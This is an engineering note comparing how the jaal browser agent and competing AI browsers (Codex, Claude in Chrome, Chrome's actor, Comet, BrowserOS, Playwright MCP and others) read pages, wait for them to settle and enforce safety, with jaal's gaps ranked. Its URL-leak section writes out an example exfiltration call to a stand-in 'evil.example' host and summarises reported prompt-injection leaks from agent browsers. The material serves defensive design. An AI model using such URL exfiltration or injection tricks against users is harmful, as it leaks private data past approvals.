# Browser use: how the others do it, and jaal's gaps

Written 2026-12-10. It compares jaal's browser use (docs/ai.md section 4, built in A3, A4, A4b and A4d) with the current versions of the tools and products below, then ranks what jaal lacks by how much it would change real tasks.

Sources, all read on 2026-12-09 or 2026-12-10:

- **Codex.** The bundled browser plugins on this laptop (26.1120) and in the installed Codex app (26.1201), including `@oai/cua` 0.2.8, the prompt docs and a real browser session from Nov 30. This re-checks the Dec 3 teardown in the T3 thread "Reverse Engineer Codex Browser Usage". Version 26.1021 is gone from disk, so "new since Dec 3" means new against that thread's summary.
- **Open source, from code.** BrowserOS `cc21bc6`, Playwright MCP (now inside the playwright repo, `0414116`), Chrome DevTools MCP 1.16.0, browser-use 1.0.12 with browser-harness, Stagehand 4.5.0, and Vercel's agent-browser 0.45.0.
- **Closed products.** The Claude in Chrome extension 1.0.112 (its shipped JavaScript, read as data), Chrome's own agent code ("actor", `chrome/browser/actor`) in the M156 checkout jaal builds on, and vendor docs, system cards and security posts for Comet, OpenAI, Dia, Opera Neon and Brave. Claims from security researchers are marked as reported.
- **jaal.** The code on main at `64d2f9d4`, and a new real-page check, `engine/scripts/check-browser-tasks.ts`, run on a Depot Windows runner with the alpha.5 engine.

## Status changes since Dec 3

- ChatGPT Atlas is retired. OpenAI's help center says it "has been retired" ([help](https://help.openai.com/en/articles/12628199-using-ask-chatgpt-sidebar-and-chatgpt-agent-on-atlas)). Its agent lives on in the ChatGPT desktop app and a Chrome extension.
- Edge retired Copilot Mode in May 2026 ([Edge blog](https://blogs.windows.com/msedgedev/2026/05/13/new-updates-to-edge-across-desktop-and-mobile/)). Dia still doesn't click or type on pages; it uses connectors only ([changelog](https://www.diabrowser.com/changelog)).
- Codex now has a second REPL server, `cua_repl` (tools `js`, `js_reset` and a hidden `turn_ended`), with one `cua` API for browsers and Windows apps. Its accessibility-tree mode sits behind the `codex-browser-use-tinysky` flag. On Windows the browser backends talk over named pipes `\\.\pipe\codex-browser-use-<uuid>`.
- Playwright MCP added named snapshot revisions and a "changes since r1" diff on Dec 9. After an action it still writes the snapshot to a `.yml` file and replies with a link.
- Stagehand added `getByPrompt()` on Dec 7. It builds candidates from Chromium's annotated page content, the format Gemini in Chrome uses.
- BrowserOS still hasn't published the write-up behind its ~102 s and 21.6k tokens against ~192 s and 29.4k for chrome-devtools-mcp. Its README says so at HEAD. Treat the figures as claims.
- WebMCP is in an origin trial from M149 to M156 ([Chrome status](https://chromestatus.com/feature/5117755740913664)). Few sites expose tools yet.

## How each one works

| | Page as the model sees it | What an action returns, and the wait | Code tool | Safety in the browser |
|---|---|---|---|---|
| **Codex** (in-app browser, 26.1201) | AX text, one tab-indented line per node: `9 pop up button Description: Language, ID: lang-menu-toggle`. States in parentheses, such as `(collapsed)` and `(opacity: 0)`. Frames, including cross-origin ones, merged into one tree. No size cap | A diff: `~` changed, `+` added, `Removed element IDs: 18, 21-37`, or "There has been no change". Waits for commit and first paint (5 s each), then for AX events to stop for 50 to 100 ms, capped at 750 ms; recaptures once if the tree looks sparse | Node REPL with the `cua` library; Playwright locators as a fallback | CDP allow-list, approval per origin and per embedded frame origin, 16 fixed refusal reasons marked retryable or not, an audit record on every result. No untrusted-content markers |
| **Claude in Chrome** (1.0.112) | Its own DOM-built tree with `ref_N` ids, interactive or all, up to 50k characters. Passwords, codes and cards redacted. `find` asks a small model | Short text: "Clicked", "the link opened in a new tab N". `browser_batch` stops at the first error | `javascript_tool` in the page | Three approval modes; a server-side classifier on every action; only the user's real replies count as approval. Published attack success below 0.08% on Opus 4.8 (method not stated) |
| **Chrome actor** (Gemini auto browse, M156 code) | Annotated page content plus a screenshot; cross-site frames blanked | Typed errors just before input: obscured, changed, offscreen, frame moved. Settle: at least 1 s, 4 s timeout, paint stability, 600 ms after Enter | WebMCP page tools | A critic model that never sees page text, per-task origin sets, model-written URLs limited to known public URLs, raw-IP and lookalike blocks |
| **Comet** | AX tree as YAML (reported by Zenity) | Couldn't confirm | None known | Content classifiers (BrowseSafe, F1 about 0.91). Several reported leaks went out through GET URLs |
| **BrowserOS neo** | `- button "Save" [ref=e1]`, frames stitched inline with per-frame coverage | Diff with 3 lines of context; mutation-quiet 100 ms, 600 ms budget, 1.5 s after navigation | `run`: rquickjs, 64 MiB, 60 s, `Promise.all` across tabs, saved per-site helpers | Nonce markers with the origin, secret fills, read-only runs |
| **Playwright MCP** | YAML aria snapshot, frames inline with `fN` refs | Revision diff that keeps unchanged ancestors and marks skipped siblings `...`, inline when under 4,000 characters. Fixed 500 ms wait, then the action's requests (5 s cap), then 500 ms | `browser_run_code_unsafe`, unsandboxed by its own description | Its docs say its origin lists are not a security boundary |
| **Chrome DevTools MCP** 1.16 | `uid=1_2 textbox "username" focused` | "Successfully clicked"; snapshot on request. DOM quiet 100 ms, 3 s cap | `evaluate_script` in the page | Little |
| **browser-use** 1.0 | `[id] role "name" = value`, `*` marks new ids, 3,000-character cap | One line per action: navigated, page changed, no change. DOM quiet 80 ms; ignores requests older than 1.5 s; 800 ms cap | The whole agent is Python over raw CDP, not sandboxed | Secrets typed by name; a judge flags injection after the run |
| **Stagehand** 4.5 | Hybrid DOM and AX tree, sent to a model inside `act` | Network quiet 500 ms, 5 s cap; checks what is under the click point (Dec 10) | The SDK itself | Domain policy; `%var%` secrets |
| **agent-browser** 0.45 | `- button [ref=e2] hint="icon:trash; in:Blue mug"`, scoped to the topmost modal | `--observe` adds a change summary plus `network: still loading` and `page error:` lines | `eval`, behind a policy | Content boundaries, action categories, allowed domains |
| **jaal** today | `e5 button "Sign in"` lines between nonce markers; same-process frames claimed, but the engine reads only the main frame's tree | Net diff per batch with `+ ~ -`. The engine waits 120 ms and for loading to stop; the tool layer then refetches the whole tree every 100 ms until two samples differ by under 1%, 5 s cap. No network wait | `run`: QuickJS sandbox, synchronous calls, no page script | Engine-held approval for bodies sent to the page's site, sign-in through the vault, CDP allow-list, fixed refusals |

## Measured on jaal

`check-browser-tasks` drives a thread's real tools through eleven loopback page patterns, five rounds each, on the alpha.5 engine. Results are in [the table below](#before).

<a id="before"></a>
PENDING

## Gaps, ranked by effect on real tasks

Each gap says what breaks, the evidence, the fix, and where the fix goes: agent side (ships on today's engine) or the next engine batch.

### 1. Following a link to another site crashes the browser (capability)

A thread's lease is bound to the origin it started on. When a click commits a page on another origin, DevTools force-detaches every session that may not attach to the new URL, in one loop over raw pointers. The service's session comes first, and its `AgentHostClosed` called `EndLease`, which destroyed the request guard and freed the guard's session while the loop still held it. On Depot the browser exited about 200 ms after the first cross-site click, and every later task aborted (run 48651184553). Before that, the shell dropped the tab from the thread and told the model "This browser action is blocked." Search, then open a result, is the most common real task, and every one of them crosses origins.

Every other tool keeps working across sites: Codex asks per origin and keeps the tab, Claude in Chrome and BrowserOS keep their tab group, and Chrome's actor keeps per-task origin sets.

Fix (#185 and #183): the lease ends on the next task, outside DevTools' loop. The batch stops with `left_site`, the shell keeps the tab and leases it again on the new site, and the act reply shows the new page. A new lease brings a new request guard, which fails closed until it is ready, so approvals keep working. Outside agents still lose the tab, since their grant names one site.

### 1b. A second tab on the same site can't be leased (capability)

The request guard registers its origin in a set that allows one guard per site (`BeginGuardingServiceWorkers`). While one agent tab holds a site, `open` on another page of that site fails after 5 s with "Browser tab closed or its lease ended". In the first measured run, every task after the first failed this way. Fix (#183, agent side): before leasing, the shell takes the lease from an idle agent tab on the same site; that tab leases again when next used. A tab that is mid-call keeps its site, and the other tab's calls wait for it.

This leaves a gap. A page whose lease moved to another tab has no request guard until the agent uses it again, so a write it delayed by a few seconds (an undo toast, an autosave) goes out without an approval card. The same already happens when a run ends. A per-origin count in the engine patch closes it by letting both tabs hold leases at once. It missed the Dec 11 engine build.

### 2. Settle misses results that arrive late, and costs a full tree per sample (reliability, speed)

The engine waits 120 ms and for loading to stop. Then the tool layer fetches the whole AX tree every 100 ms until two samples differ by under 1%. Nothing watches the network, so a search whose results arrive 700 ms after Enter reads as settled with no results, and the model has to look again. docs/ai.md already calls for "requests the action started within 150 ms have finished, within a 2 s budget"; the engine never got it.

Codex waits on AX events (50 to 100 ms quiet, 750 ms cap). browser-use waits for 80 ms of DOM quiet and for requests younger than 1.5 s. Playwright waits for the requests the action started. Chrome's actor waits 600 ms after Enter.

Fix: the `wait {text}` action docs/ai.md already lists (agent side, now), and request tracking plus AX-event quiet in the engine (engine batch).

### 3. Clicks don't hover first, and there is no hover (reliability)

A click sends only mouse down and up at the element's center. Menus that open on hover never open, and some buttons ignore a click without a preceding move. Codex sends `mouseMoved` before every click, and Claude in Chrome has `hover`. Fix: a move before each click and a `hover` action (engine batch).

### 4. A `confirm()` or `beforeunload` dialog stalls the tab (capability)

The engine has no dialog handling. The click's input event never acknowledges while the dialog is open, so the act waits for its 15 s timeout and the lease ends. Codex exposes `tab.getJsDialog()` with accept and dismiss; Playwright has `browser_handle_dialog`; Claude in Chrome handles `beforeunload`. Fix: report the dialog in the act reply and add a `dialog` action (engine batch).

### 5. Tabs the page opens don't join the thread, and there is no back (capability)

A `target=_blank` link opens a tab the agent can't see. It lands in Today unless the agent's tab was in front. There is no back or forward, so a wrong click costs a fresh `open`. Codex, Claude in Chrome and Playwright all report new tabs and offer back. Fix, agent side: a tab opened from an agent tab mid-action joins the thread and the reply says `opened tab <id>`; `act` gains `back` and `forward`.

### 6. Frames are invisible (capability)

docs/ai.md says same-process frames are part of the snapshot, but the engine calls `Accessibility.getFullAXTree` for the main frame only, and the hit test refuses any target outside it. Embedded checkout, coupon, comment and support forms can't be read or filled. Codex merges every frame, including cross-origin ones, with an approval per frame origin; BrowserOS, Playwright and agent-browser inline frames with per-frame refs. Fix: same-process frames first, cross-origin frames with their own approval later (engine).

### 7. Data can leave through a URL (safety)

Approvals hold requests that send a body to the page's site. A GET to any site passes, so `open("https://evil.example/?d=<secret>")` or a link the page planted leaks data without a prompt. Dia, OpenAI and Chrome each added URL provenance after this exact leak: a model-written URL goes through only when it traces back to the user's prompt, a link the agent saw, or an earlier navigation. Trail of Bits' Comet exploits all used GETs. This changes the recorded rule "Reading, searching and GET forms pass", so it waits for the developer.

### 8. Lines carry too little (tokens, reliability)

Links show no target, controls show no DOM id, and icon-only buttons show no name, so the model takes a screenshot or clicks around. Codex prints the link target, the DOM id and `(opacity: 0)`; agent-browser adds hints like `icon:trash; in:Blue mug`. Diffs list removed refs one by one and lose where a change happened; Codex prints removed ranges, Playwright keeps the ancestors. Fix: link targets from the AX `url` property (engine batch, formatting agent side), ranges and a fixed no-change line (agent side).

### 9. A stale ref stops the batch (reliability)

When the page re-renders between snapshot and act, the batch stops with `stale_ref` and the model takes another step. BrowserOS and agent-browser recover a replaced element only when its role and name are unique on the new page. Fix: the same recovery, once per batch, agent side.

### 10. The eval runs on synthetic pages only (measurement)

`ai/browser-run-eval.ts` and the budget test use scripted page data, not the engine. Gaps 1 to 6 never show there. `check-browser-tasks` now runs eleven page patterns through the real engine on Depot and reports time and tokens per call.

### Later

- A check that never sees page text, run before effectful actions: Chrome's critic, Brave's checker and Anthropic's action classifier. It costs a model call per effect.
- Approvals that record which input came from the user, as Claude in Chrome does after Trail of Bits' fake-user-request attack on Comet.
- Saved per-site helpers (BrowserOS `saveHelper`, Stagehand's action cache), stored per profile and shown to the user.
- Topmost-modal scoping of the snapshot (agent-browser), and naming what covers a click target.


## What jaal already does that the others now do too

- Indexed lines with refs that never name a different element, and one net diff per batch. Codex, BrowserOS, Playwright and agent-browser all converged on this.
- Nonce markers around page text. BrowserOS and agent-browser have them; Codex doesn't.
- A sandboxed code tool. BrowserOS uses the same engine (rquickjs). Playwright and browser-use run model code unsandboxed.
- The overlay drawn outside the page. browser-use moved its highlight out of the page on Dec 8; Claude in Chrome still injects its cursor.
- Approval held in the engine for effects, and passwords filled without the model seeing them.

## Not worth copying

- Codex's 30k characters of docs on the first call. jaal's 2,200-token tool budget is better.
- Playwright's post-action snapshot in a file. Only agents that can read files see it.
- Fixed 500 ms or 1 s waits. They cost every action.
- Screenshots as the main view of a page.
- Asking before every fetch. Dia tried it and called it unworkable.

## Couldn't confirm

- BrowserOS's benchmark method; Codex's diff thresholds (compiled into WebAssembly); how Atlas saw pages; how Comet waits; how Anthropic measured the 0.08% figure.
- None of the speed or token numbers above come from running those tools. jaal's numbers come from `check-browser-tasks`.
